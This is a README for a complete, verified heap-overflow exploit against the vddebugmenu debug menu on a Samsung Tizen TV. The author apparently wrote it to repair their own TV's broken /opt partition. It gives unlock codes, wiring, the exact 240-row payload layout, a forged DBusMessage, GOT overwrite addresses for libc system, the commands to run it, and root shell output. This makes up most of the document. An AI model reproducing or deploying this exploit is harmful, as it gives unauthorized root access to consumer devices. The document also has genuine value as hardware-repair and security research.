# TV vddebugmenu Auto-test exploit — standalone reproduction

This directory contains a clean, standalone copy of the final working TV
exploit.

## Hardware (relevant summary)

| Item      | Value                                                                                              |
| --------- | -------------------------------------------------------------------------------------------------- |
| TV        | Samsung UE55MU6655U, 55", 2017 platform                                                            |
| SoC / CPU | Samsung Kant-M SDP1601; 4x Cortex-A57, 32-bit system                                               |
| RAM       | About 2 GB (TV boots the `sdp1601-2G` configuration)                                               |
| eMMC      | 8 GB; p19 is active rootfs, p21 is `/opt` (VDFS, 4.44 GB, damaged)                                 |
| Software  | Tizen 3.0.0, Linux 4.1.10, glibc 2.20-2014.11, libdbus 3.14.6; UEP signatures, Smack, partial ASLR |
| Serial    | `/dev/ttyS0`, 115200 8N1, 3.3 V; use MICOM or DEBUG connector, never both                          |
| Codes     | kernel/input unlock `20175686`; debug menu code `20089999`                                         |

Fault: partition 21 (`/opt`) does not mount
(`fsm build error (mmcblk0p21,ret:-22)`), so the TV never reaches its main
application.

## Enabling the debug interface

### 1. Debug mode by IR (repeat before each test)

Debug mode is needed for full logs. The Bus Pirate sends the IR sequence
`MUTE 3 6 9 EXIT` from a script on its own drive (`irdebug.scr`). A copy of
that script is in this directory; copy `irdebug.scr` to the root of the
Bus Pirate `BUS_PIRATE6` drive.

- Wiring: `IO0 -> 1 kOhm -> TV IR pin`, `GND -> GND`.
- Let the TV run for about 30 seconds before sending.

```bash
./tv_debug_on.py -y
```

The notes say debug mode lasts one boot, so repeat this before each test.
`tv_debug_on.py` uses the Bus Pirate terminal port (`...-if00`), not BPIO2.

### 2. Serial wiring

- `IO4 -> 1 kOhm -> TV RX`
- `IO5 <- TV TX`
- `GND -> GND`; `VOUT` not connected.
- Use MICOM or DEBUG, never both.

### 3. RS232 jack (already done once, saved)

The "RS232 jack" setting was set to Debug (0) in EEPROM byte `0x3E5F` by
sending `1F 08 83 00 8B` at 9600 baud. The included script reproduces that:

```bash
./tv_rs232_debug.py -y
```

It uses serial wiring and BPIO2, resets the TV through IO7, and sends the
frame every 0.6 s from 4.0 s to 9.0 s after the first TV byte. It expects the
TV reply `OpCode[0X83] Result[1]` (or raw `1F 0C 83 01 8E`); the next boot
shows `RS232 is 0`.

Do not run it again unless needed: the first frame also resets picture, sound
and 4 factory items. The port now stays at 115200 and `TIFADaemon` no longer
switches it to 9600.

### 4. Unlock the serial input (every boot)

About 10 seconds after power-on, send:

```text
20175686<CR>     unlock code (SELP_ENABLE on the kernel command line)
20089999<CR>     opens the VDTizen Debug Menu
```

Enter must be CR (`0x0D`). After unlock, the kernel drops characters other
than `0-9 A-F`, space, backspace and Enter. Prefix any other character with
Ctrl-V (`0x16`). `~~bye` locks the input again. `buspirate_wrapper.py` sends
both codes and does the Ctrl-V quoting automatically.

## Files

| File                   | Purpose                                                                                                                |
| ---------------------- | ---------------------------------------------------------------------------------------------------------------------- |
| `tv_debug_on.py`       | Sends the Bus Pirate IR script (`MUTE 3 6 9 EXIT`) to enable TV debug mode.                                            |
| `irdebug.scr`          | Bus Pirate IR script for `MUTE 3 6 9 EXIT`; copy to the Bus Pirate drive.                                              |
| `tv_rs232_debug.py`    | Sets the TV "RS232 jack" setting to Debug (0) once over BPIO2.                                                         |
| `tv_payload.py`        | Generates the TV payload on stdout (UART-ready by default).                                                            |
| `buspirate_wrapper.py` | Resets the TV through Bus Pirate 6 BPIO2, navigates the menu, sends the generated payload, and prints the UART stream. |
| `emu.py`               | Runs the TV-style payload against a root filesystem under qemu-arm + bwrap.                                            |

## Quick start

### 1. Generate UART payload only

```bash
./tv_payload.py "id;ls;id" > payload.bin
```

Default command is `id;ls;id`.

By default stdout is encoded for the TV serial port: 115200 8N1, CR line
endings, Ctrl-V quoting for the TV input filter, and the initial `20175686`
kernel unlock line. It can be sent to a raw host UART device:

```bash
stty -F /dev/ttyUART 115200 cs8 -cstopb -parenb raw -echo
./tv_payload.py "id;ls;id" > /dev/ttyUART
```

- The UART stream assumes the TV has booted and its debug-menu service is
  ready. For reset, menu waiting, and prompt-aware navigation use
  `buspirate_wrapper.py`.
- Stream size depends on the command: `id;ls;id` is 3550 bytes (fits the TV's
  4096-byte input buffer), the partition-dump command is 4406 bytes and the
  partition-apply command is 4314 bytes. For those longer commands use
  `buspirate_wrapper.py`, which sends menu steps with waits instead of one
  large blob. `tv_payload.py` prints a stderr warning when the UART stream
  exceeds 4096 bytes.
- `--no-unlock` omits the initial `20175686` line if the TV is already
  unlocked.
- `--raw` emits the old newline-delimited logical input, byte-identical to the
  proven TV payload files, for comparison and emulator use.

### 2. Run against the TV through Bus Pirate 6 BPIO2

```bash
./buspirate_wrapper.py "id;ls;id" > uart_capture.txt
```

Useful options:

```bash
./buspirate_wrapper.py -w 60 -m "YOU CAN POWER OFF" "find /" > capture.txt
./buspirate_wrapper.py -p /dev/serial/by-id/usb-Bus_Pirate_Bus_Pirate_6_6buspirate-if02 \
    "mkdir -p /tmp/usb; mount ...; . /tmp/usb/script.sh" > capture.txt
```

- All TV UART bytes go to stdout.
- Status messages go to stderr.
- Default wait after sending payload is 30 seconds (`-w`).
- Default success text is `uid=` (`-m`); for long commands use a suitable marker.
- The Bus Pirate terminal port (`/dev/ttyACM0`) is not used.
- Activate the BPIO2 virtualenv first (`. bpio2-venv/bin/activate`); it provides
  `pybpio`.

### 3. Run under qemu/emulator

```bash
./emu.py /path/to/tv-rootfs "id;ls;id"
```

`ROOTFS` is the extracted TV root filesystem, which must contain
`/usr/bin/vddebugmenu`. The runner uses `qemu-arm-static`, `bwrap`, a private
`dbus-daemon` and `script`.

It uses `tv_payload.py --emulator`: the same TV exploit path, adapted to the
qemu layout:

- Same menu path and count **240**.
- Same row 0 `D` UTF-8 string.
- Same libdbus GOT -> libc `system` -> `system("sh\t")` trigger.
- Same queued command and `exit`.
- `body.str = 0x4328e810` instead of TV `0x4328e814`.
- Cached `DBusMessage` rebuilt at row 11/12 instead of TV row 239.
- `MALLOC_TOP_PAD_=1048576` so heap covers TV address `0x96873`.
- Shell lines sent after the prompt / fallback delay to mimic UART timing.

Usage details:

```bash
./emu.py [--timeout 30] [--delay 5] ROOTFS ["command ..."]
```

TV UART output is streamed to stdout. Status goes to stderr. Qemu usually
prints a SIGSEGV after `exit`, after the shell command has already completed.

To generate only the payload:

```bash
./tv_payload.py --emulator "id;ls;id" > qemu_input.bin
```

## Exploit summary

Target: Tizen TV `vddebugmenu`, library `libCSI-debugmenu.so.0.3`.

The Auto-test function allocates a small `g_list` array, then reads many result
rows into it, overflowing adjacent heap memory. On the TV, 240 rows place the
cached `DBusMessage` at:

```text
g_list + 239*128 + 32
```

### Payload layout

- Round 1 warm-up: Auto test count=1, row `A`.
- Round 2: Auto test, time=1, count=240.
- Row 0: 20-byte UTF-8 string:

```text
e4 8d a5 42 41 41 41 f4 81 a9 94 42 c5 88 26 f0 a4 87 90 42
```

- Rows 1..54 and 62..238: `AAAA`.
- Rows 55..61: one NUL byte (preserve DBusConnection fields).
- Row 239: 127-byte reconstructed cached `DBusMessage`:
  - `refcount = 0`
  - `header.data.str = 0x00096873` (bytes at `msg+4` become `73 68 09 00`
    = `"sh\t\0"`)
  - `header.data.len = 0`, `header.data.alloc = 0x1000`
  - header fields `0xffffffff` at `msg+0x14..0x38`
  - `msg+0x3c = 0x00010006`
  - `body.str = 0x4328e814`, `body.len = 0`, `body.alloc = 0x1000`
  - remaining fields zero / `0x00ffffff` at `msg+0x5c`
- Lines after row 239 are read by the root shell launched on the TV.

### Why it works

`body.str = 0x4328e814` makes row 0's body write align to the TV's libdbus
GOT slots:

- `D[0..3] = 0x42a58de4` keeps `pthread_mutex_lock` valid (ARM/even address).
- `D[8..11] = 0x4294a981` keeps `strlen` valid.
- `D[16..19] = 0x429087a4` installs libc `system` into
  `_dbus_header_get_byte_order@got`.

libdbus calls `_dbus_header_get_byte_order` with `r0 = msg+4`. At `msg+4` are
the little-endian bytes of `header.data.str = 0x00096873`:

```text
73 68 09 00  ->  "sh\t\0"
```

So libdbus executes `system("sh\t")`, starting an interactive root shell on the
serial UART. The generator queues the requested command followed by `exit`.

## Known TV/emulator differences

- TV effective write/GOT alignment is 4 bytes different from the emulator:
  TV works with `body.str = 0x4328e814`; emulator needs `0x4328e810`.
- `pthread_mutex_lock@got` is the even ARM address `0x42a58de4`.
  Writing `0x42a58de5` sets the Thumb bit and causes SIGILL inside libpthread.
- In this trigger path, direct libc `system = 0x429087a4` works; the
  vddebugmenu `system@plt = 0x13968` did not produce shell output.
- Cached `DBusMessage` heap offset differs:
  - TV: `g_list + 239*128 + 32` (row 239 offset 32);
  - emulator: `g_list + 11*128 + 64` (row 11 offset 64).
  This is why the emulator rebuilds the same message at row 11/12.
- TV heap reaches `0x96873` (heap about `0x28000..0xaf000`), so the fake
  `header.data.str = 0x00096873` is usable. Stock emulator heap does not map
  that address; use `MALLOC_TOP_PAD_=1048576` as `emu.py` does.
- TV UART input arrives incrementally; qemu stdin from a file lets
  `vddebugmenu` stdio read ahead and consume the shell lines. `emu.py` waits
  for the shell prompt or fallback delay before sending the command and
  `exit`.
- ASLR is partial on the TV:
  - fixed: `vddebugmenu` (`0x10000`), heap (`0x28000..0xaf000`), prelinked
    libc/libdbus/libpthread/ld;
  - randomized: stack and dynamically loaded `libCSI-debugmenu`.
- Heap contents depend on prior TV activity, but the cached-message slot
  position is deterministic for this menu sequence.

## Verified results on the real TV

Root command execution:

```text
sh-3.2# id;ls;id
uid=0(root) gid=0(root) context="System"
bin   dev   lib       mnt        proc  sbin  tmp              usr
boot  etc   lost+found opt       root  srv   %{TZ_SYS_RW_APP}  var
core  home  media     prelink.cache run  sys   %{TZ_USER_HOME}  zone
uid=0(root) gid=0(root) context="System"
```

Also verified:
- Partition dump: dumped `/dev/mmcblk0p21` to USB, 4,764,917,760 bytes
  (18 files), `DUMP21: DONE, NO ERROR`.
- Partition repair: 8 blocks written and verified,
  `APPLY21: DONE, NO ERROR`.

## Requirements

- Debug mode enabled through `tv_debug_on.py`; copy `irdebug.scr` to the
  Bus Pirate drive, and use the Bus Pirate terminal port `...-if00` for IR.
- Python 3 with pyserial for `tv_debug_on.py`.
- Bus Pirate 6 in BPIO2 mode for the exploit and `tv_rs232_debug.py`; BPIO2
  port: `/dev/serial/by-id/usb-Bus_Pirate_Bus_Pirate_6_6buspirate-if02`.
- Python virtualenv providing `pybpio` for the wrapper and `tv_rs232_debug.py`;
  activate it before running them (`. bpio2-venv/bin/activate`).
- RS232 jack already set to Debug (step 3 above; do not run `tv_rs232_debug.py`
  again unless needed).
- For `emu.py`: `qemu-arm-static`, `bwrap`, `dbus-daemon`, `script` and
  `setarch`, plus an extracted TV root filesystem.
- USB stick mounted on TV at `/tmp/usb` only for the partition dump/apply
  commands; not needed for the core root shell.

## Offline verification (no TV access)

Checked on 2026-12-31 without touching the TV:

- `tv_debug_on.py` compiles and its `--help` works. A fake serial port drove
  it through prompt detection, `script irdebug.scr`, `# finished`, `m hiz`,
  HiZ confirmation and DTR/RTS setup.
- `tv_rs232_debug.py` compiles and its `--help` works. A fake BPIO2 client
  verified 9600-baud setup, reset, one `1F 08 83 00 8B` frame, Result[1]
  detection, and PSU disable.
- `tv_payload.py --raw CMD` matches the three proven TV inputs byte-for-byte
  (root shell, partition dump, and partition apply commands).
- `./emu.py ROOTFS "id;ls;id"` ran the TV-style payload
  under qemu/vddebugmenu: shell prompt `sh-3.2$` appeared, `id;ls;id`
  executed (`uid=1000`, `context="kernel"`), and `exit` ran.
- `tv_payload.py --emulator` now emits the TV-style 240-row payload with the
  cached message at row 11/12 and `body.str=0x4328e810`.
- Default UART output starts with `20175686\r`, uses CR endings and Ctrl-V
  quoting. Sizes: `id;ls;id` 3550 bytes, partition-dump command 4406 bytes,
  partition-apply command 4314 bytes. Raw `--raw` output for all three matches
  the proven TV inputs; the dump/apply runs used prompt-aware wrapper sends,
  not the single UART blob.
- `encode_text` and `encode_row` preserve the proven TV quoting/CR rules.
- A fake BPIO2 client drove the wrapper through reset, menu navigation, row
  transmission, UART match detection, and PSU disable without hardware.
- All five Python scripts compile.
